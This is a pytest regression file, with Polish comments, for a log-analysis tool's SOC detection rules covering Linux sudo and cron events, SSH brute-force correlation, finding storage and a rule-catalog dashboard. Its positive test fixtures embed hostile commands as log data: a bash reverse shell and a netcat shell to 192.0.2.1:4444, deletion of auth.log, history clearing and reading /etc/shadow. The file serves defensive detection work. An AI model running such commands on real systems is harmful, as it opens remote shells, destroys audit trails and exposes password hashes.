"""Regresje zakresu SOC: wymagane źródła, komendy, kaskada i korelacja hostów."""

from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from streamlit.testing.v1 import AppTest

from log_analyzer.api import main
from log_analyzer.contracts import AnalyzeRequest, Finding, ModelPredictionItem, ModelPredictionResponse
from log_analyzer.detection.catalog import RULE_NAMES, RULES_VERSION, rule_definition
from log_analyzer.detection.soc_rules import SOC_RULES, match_soc_rules
from log_analyzer.detection.rules import evaluate_ssh
from log_analyzer.parsing.parser import parse_logs
from log_analyzer.storage import sqlite_repo


def linux(program, message):
    return f"Dec 14 12:00:00 host01 {program}[100]: {message}"


def sudo(command):
    return linux("sudo", f"alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND={command}")


@pytest.mark.parametrize("rule_id,raw", [
    ("SOC-LNX-001", linux("crontab", "(root) REPLACE (root)")),
    ("SOC-LNX-002", linux("useradd", "new user: name=backup2, UID=1001, GID=1001, home=/home/backup2, shell=/bin/bash")),
    ("SOC-LNX-003", sudo("/usr/bin/rm -f /var/log/auth.log")),
    ("SOC-LNX-003", sudo("/usr/bin/truncate -s 0 /var/log/auth.log")),
    ("SOC-LNX-003", sudo("/bin/sh -c ': > /var/log/auth.log'")),
    ("SOC-LNX-004", sudo("/bin/bash -c 'history -c'")),
    ("SOC-LNX-004", sudo("/bin/sh -c 'export HISTFILESIZE=0'")),
    ("SOC-LNX-004", sudo("/bin/rm /home/alice/.bash_history")),
    ("SOC-LNX-005", sudo("/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1'")),
    ("SOC-LNX-005", sudo("/usr/bin/nc -e /bin/sh 192.0.2.1 4444")),
    ("SOC-LNX-006", sudo("/usr/bin/cat /etc/shadow")),
])
def test_linux_positive_examples_have_scoped_matches(rule_id, raw):
    assert rule_id in match_soc_rules("Linux", raw)
    assert not match_soc_rules("SSH", raw)
    assert not match_soc_rules("Windows", raw)


@pytest.mark.parametrize("raw", [
    linux("crontab", "(root) LIST (root)"),
    linux("logger", "(root) REPLACE (root)"),
    linux("useradd", "new user: name=otherroot, UID=000, GID=0"),
    linux("logger", "useradd: new user: name=alice, UID=1000"),
    sudo("/bin/echo 'rm /var/log/auth.log'"),
    sudo("/bin/echo 'cat /etc/shadow'"),
    sudo("/bin/echo HISTFILESIZE=0"),
    sudo("/bin/cat /etc/passwd"),
    sudo("/bin/cat /etc/shadow.backup"),
    sudo("/bin/cat /home/alice/.bash_history"),
    sudo("/bin/bash -c 'history -w'"),
    sudo("/bin/cat /var/log/auth.log"),
    sudo("/bin/rm /tmp/var/log/auth.log"),
    sudo("/bin/rm --help /var/log/auth.log"),
    sudo("/bin/sh -c 'echo ok >> /var/log/auth.log'"),
    sudo("/bin/nc -l 4444"),
    sudo("/bin/bash -i"),
    sudo("/bin/sh -c 'echo example /dev/tcp/192.0.2.1/4444'"),
    linux("logger", "alice : COMMAND=/bin/cat /etc/shadow"),
    "alice : COMMAND=/bin/cat /etc/shadow",
    sudo("/bin/sh -c 'broken quotation"),
])
def test_linux_negative_examples_do_not_claim_command_execution(raw):
    assert not match_soc_rules("Linux", raw)


def normal_prediction(request):
    return ModelPredictionResponse(model_id=request.model_id, title="Test", dataset="Linux", task="test",
        training_type="unsupervised", detection_status="completed", input_count=len(request.logs),
        predicted_count=len(request.logs), anomaly_count=0, note="Test.",
        predictions=[ModelPredictionItem(item_id=f"linia {i}", label="normal", score=0.1,
                                         score_type="outlier_score") for i, _ in enumerate(request.logs, 1)])


def test_generic_diagnostic_does_not_block_model_and_command_metadata_is_saved(model_artifacts, monkeypatch):
    calls = []
    def predictor(request):
        calls.append(request.logs)
        return normal_prediction(request)
    monkeypatch.setattr(main, "predict_model", predictor)
    raw = linux("worker", "error rate remains within the accepted threshold")
    security = sudo("/bin/cat /etc/shadow")
    client = TestClient(main.app)
    r = client.post("/api/v1/analyze/model", json={"logs": [raw, security], "model_id": "linux_outlier"})
    assert r.status_code == 200, r.text
    result = r.json()
    assert calls == [[raw]]
    assert [event["decision_source"] for event in result["events"]] == ["model", "rules"]
    assert result["events"][1]["parameters"]["command"] == "/bin/cat /etc/shadow"
    assert result["events"][1]["host"] == "host01"
    assert any("LOG-001" in finding["rule_ids"] for finding in result["findings"])
    assert any("SOC-LNX-006" in finding["rule_ids"] for finding in result["findings"])
    assert client.get("/api/v1/findings/grouped", params={"category": "security"}).json()["total"] == 1
    assert client.get("/api/v1/findings", params={"category": "diagnostic"}).json()["total"] == 1
    assert client.get("/api/v1/findings", params={"category": "invalid"}).status_code == 422


def test_category_filter_counts_before_pagination_and_keeps_saved_category():
    for index in range(3):
        rule = rule_definition("LOG-001")
        if index < 2:
            rule.category = "security"  # Zapis wersji ma pierwszeństwo przed dzisiejszą klasyfikacją.
        finding = Finding(finding_id=f"f{index}", analysis_id="a", event_ids=["e"],
            rule_ids=["LOG-001"], rule_definitions=[rule], title="Test", reason="Test")
        sqlite_repo.zapisz_analize('{"analysis_id":"a' + str(index) + '","findings":[' + finding.model_dump_json() + ']}')
    result = sqlite_repo.pobierz_wykrycia(category="security", limit=1, offset=1)
    assert result["total"] == 2 and len(result["findings"]) == 1


def test_pending_definitions_do_not_run_on_raw_windows_or_linux():
    pending = {key for key, rule in SOC_RULES.items() if not rule["active"]}
    assert len(pending) == 9
    assert all(rule_definition(key).availability == "requires_source" for key in pending)
    assert all(key in RULE_NAMES for key in pending)
    for source in ("Windows", "Sysmon", "Linux", "SSH", "raw"):
        assert not pending.intersection(match_soc_rules(source, "EventID=1 sqlservr.exe powershell.exe /etc/shadow"))


def ssh(index, host="host-a", success=False):
    message = "Accepted" if success else "Failed"
    return f"2026-12-01T10:00:0{index} {host} sshd[{index+1}]: {message} password for admin from 192.0.2.10 port {5000+index} ssh2"


def test_ssh_burst_and_success_cannot_join_different_hosts():
    events = parse_logs([ssh(i, "host-a" if i < 3 else "host-b") for i in range(5)], "ssh", "a")
    assert not evaluate_ssh(events, "a")
    events = parse_logs([ssh(i) for i in range(3)] + [ssh(3, "host-b", True)], "ssh", "a")
    assert not any("SSH-004" in finding.rule_ids for finding in evaluate_ssh(events, "a"))
    events = parse_logs([ssh(i) for i in range(3)] + [ssh(3, "host-a", True)], "ssh", "a")
    assert any("SSH-004" in finding.rule_ids for finding in evaluate_ssh(events, "a"))
    assert not evaluate_ssh([event.model_copy(update={"host": None}) for event in events], "a")


def test_catalog_filters_pending_rules_without_claiming_support():
    page = AppTest.from_file(str(Path(__file__).resolve().parents[1] / "src/log_analyzer/dashboard/app.py"), default_timeout=15)
    page.query_params["view"] = "rules"
    page.run()
    page.selectbox(key="rule_catalog_availability").set_value("requires_source").run()
    assert not page.exception and not page.error
    assert any(item.value == "SOC-SYS-001" for item in page.text)
    assert not any(item.value == "SOC-LNX-001" for item in page.text)
    page.selectbox(key="rule_catalog_source").set_value("Sysmon").run()
    assert any(item.value == "SOC-SYS-002" for item in page.text)
    assert not any(item.value == "SOC-NET-001" for item in page.text)
    assert page.info
